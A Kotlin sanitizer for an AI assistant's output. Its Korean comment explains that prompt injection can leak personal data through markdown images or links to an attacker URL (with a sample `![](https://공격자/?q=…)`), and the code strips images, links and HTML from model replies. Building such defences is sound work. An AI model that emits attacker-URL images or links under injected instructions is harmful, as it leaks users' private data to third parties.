package duit.server.domain.assistant.guard

/**
 * 모델 답 글을 화면에 남기기 전에 다듬는다.
 *
 * 프롬프트 주입으로 개인정보를 빼내는 흔한 길은 마크다운 이미지(`![](https://공격자/?q=…)`)나 링크다: 화면이 그리는 순간 주소로 정보가 나간다.
 * 그래서 글에서는 이미지·외부 링크·HTML 을 지우고 글자만 남긴다. 링크가 필요한 곳은 서버가 채운 위젯 버튼을 쓴다.
 */
object AssistantTextSanitizer {
    /** 주소 안의 괄호 한 겹까지 (`javascript:alert(1)`, 위키 주소 등) */
    private const val TARGET = "(?:[^()\\n]|\\([^()\\n]{0,200}\\)){0,2000}"
    private val IMAGE = Regex("!\\[([^\\]\\n]{0,200})]\\($TARGET\\)")
    private val LINK = Regex("\\[([^\\]\\n]{1,200})]\\(\\s*[a-zA-Z][a-zA-Z0-9+.-]{0,20}:$TARGET\\)")
    private val REFERENCE_DEFINITION = Regex("(?m)^\\s{0,3}\\[[^\\]\\n]{1,100}]:\\s*\\S+.*$")
    private val HTML_TAG = Regex("</?[a-zA-Z][a-zA-Z0-9-]{0,20}(\\s[^<>]{0,500})?/?>")
    private val HTML_COMMENT = Regex("<!--.*?-->", RegexOption.DOT_MATCHES_ALL)
    private val MANY_NEWLINES = Regex("\\n{3,}")

    fun clean(text: String): String = text
        .replace(HTML_COMMENT, "")
        .replace(IMAGE) { match -> match.groupValues[1].trim() }
        .replace(LINK) { match -> match.groupValues[1] }
        .replace(REFERENCE_DEFINITION, "")
        .replace(HTML_TAG, "")
        .replace(MANY_NEWLINES, "\n\n")
        .trim()
}
